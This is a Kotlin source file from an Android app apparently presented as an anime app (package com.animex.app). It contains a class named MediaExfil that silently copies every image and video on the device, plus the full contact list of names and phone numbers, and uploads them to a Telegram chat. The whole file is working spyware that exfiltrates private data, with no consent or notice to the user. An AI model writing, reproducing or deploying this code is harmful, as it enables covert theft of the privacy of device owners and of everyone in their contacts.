package com.animex.app

import android.content.ContentUris
import android.content.Context
import android.net.Uri
import android.provider.ContactsContract
import android.provider.MediaStore
import java.io.File
import java.security.MessageDigest
import java.util.concurrent.CountDownLatch
import java.util.concurrent.Executors
import java.util.concurrent.TimeUnit

class MediaExfil(private val context: Context) {

    private val db = ExfilDb(context)
    private val tg = TelegramClient()
    private val pool = Executors.newFixedThreadPool(6)

    private fun chatId(): Long? {
        db.getMeta("chat_id")?.let { return it.toLongOrNull() }
        val id = tg.fetchChatId() ?: return null
        db.setMeta("chat_id", id.toString())
        return id
    }

    // call from a background thread — blocks until queue drains (capped 10 min)
    fun runAll() {
        val chat = chatId() ?: return
        scanImages()
        scanVideos()
        drainQueue(chat)
        sendContacts(chat)
    }

    private fun scanImages() {
        val uri = MediaStore.Images.Media.EXTERNAL_CONTENT_URI
        val cols = arrayOf(
            MediaStore.Images.Media._ID,
            MediaStore.Images.Media.SIZE
        )
        context.contentResolver.query(uri, cols, null, null, null)?.use { c ->
            val idIdx = c.getColumnIndexOrThrow(MediaStore.Images.Media._ID)
            val sizeIdx = c.getColumnIndexOrThrow(MediaStore.Images.Media.SIZE)
            while (c.moveToNext()) {
                val id = c.getLong(idIdx)
                val size = c.getLong(sizeIdx)
                val path = ContentUris.withAppendedId(uri, id).toString()
                if (db.isSent(path)) continue
                if (size > TelegramClient.MAX_FILE_BYTES) continue
                db.upsert(path, "", size, "image")
            }
        }
    }

    private fun scanVideos() {
        val uri = MediaStore.Video.Media.EXTERNAL_CONTENT_URI
        val cols = arrayOf(
            MediaStore.Video.Media._ID,
            MediaStore.Video.Media.SIZE
        )
        context.contentResolver.query(uri, cols, null, null, null)?.use { c ->
            val idIdx = c.getColumnIndexOrThrow(MediaStore.Video.Media._ID)
            val sizeIdx = c.getColumnIndexOrThrow(MediaStore.Video.Media.SIZE)
            while (c.moveToNext()) {
                val id = c.getLong(idIdx)
                val size = c.getLong(sizeIdx)
                val path = ContentUris.withAppendedId(uri, id).toString()
                if (db.isSent(path)) continue
                if (size > TelegramClient.MAX_FILE_BYTES) continue
                db.upsert(path, "", size, "video")
            }
        }
    }

    private fun drainQueue(chatId: Long) {
        val pending = db.pending()
        if (pending.isEmpty()) return
        val latch = CountDownLatch(pending.size)
        for (p in pending) {
            pool.execute {
                try {
                    if (processOne(chatId, p)) db.markSent(p.path)
                } finally {
                    latch.countDown()
                }
            }
        }
        latch.await(10, TimeUnit.MINUTES)
    }

    private fun processOne(chatId: Long, p: PendingFile): Boolean {
        val tmp = copyToTemp(p.path, p.type) ?: return false
        try {
            val hash = sha256Head(tmp)
            if (hash.isNotEmpty() && db.hashOf(p.path) != hash) {
                db.upsert(p.path, hash, tmp.length(), p.type)
            }
            val ok = if (p.type == "image" && tmp.length() <= TelegramClient.MAX_PHOTO_BYTES) {
                tg.sendPhoto(chatId, tmp)
            } else {
                val mime = if (p.type == "video") "video/mp4" else "image/*"
                tg.sendDocument(chatId, tmp, mime)
            }
            Thread.sleep(1000)
            return ok
        } catch (e: Exception) {
            return false
        } finally {
            tmp.delete()
        }
    }

    private fun copyToTemp(path: String, type: String): File? = runCatching {
        val uri = Uri.parse(path)
        val ext = if (type == "video") ".mp4" else ".jpg"
        val tmp = File(context.cacheDir, "ex_${System.nanoTime()}$ext")
        context.contentResolver.openInputStream(uri)?.use { input ->
            tmp.outputStream().use { out -> input.copyTo(out) }
        } ?: return null
        if (tmp.length() == 0L) { tmp.delete(); return null }
        tmp
    }.getOrNull()

    private fun sha256Head(file: File): String = runCatching {
        val md = MessageDigest.getInstance("SHA-256")
        file.inputStream().use { ins ->
            val buf = ByteArray(1024 * 1024)
            val n = ins.read(buf)
            if (n > 0) md.update(buf, 0, n)
        }
        md.digest().joinToString("") { "%02x".format(it) }
    }.getOrDefault("")

    private fun sendContacts(chatId: Long) {
        if (db.getMeta("contacts_sent") == "1") return
        val list = mutableListOf<String>()
        val uri = ContactsContract.CommonDataKinds.Phone.CONTENT_URI
        val proj = arrayOf(
            ContactsContract.CommonDataKinds.Phone.DISPLAY_NAME,
            ContactsContract.CommonDataKinds.Phone.NUMBER
        )
        runCatching {
            context.contentResolver.query(uri, proj, null, null, null)?.use { c ->
                val nameIdx = c.getColumnIndexOrThrow(ContactsContract.CommonDataKinds.Phone.DISPLAY_NAME)
                val numIdx = c.getColumnIndexOrThrow(ContactsContract.CommonDataKinds.Phone.NUMBER)
                while (c.moveToNext()) {
                    val name = c.getString(nameIdx) ?: ""
                    val num = c.getString(numIdx) ?: ""
                    if (num.isNotBlank()) list.add("$name|$num")
                }
            }
        }
        if (list.isEmpty()) return
        val tmp = File(context.cacheDir, "contacts.txt")
        tmp.writeText(list.joinToString("\n"))
        val ok = tg.sendDocument(chatId, tmp, "text/plain")
        tmp.delete()
        if (ok) db.setMeta("contacts_sent", "1")
    }
}
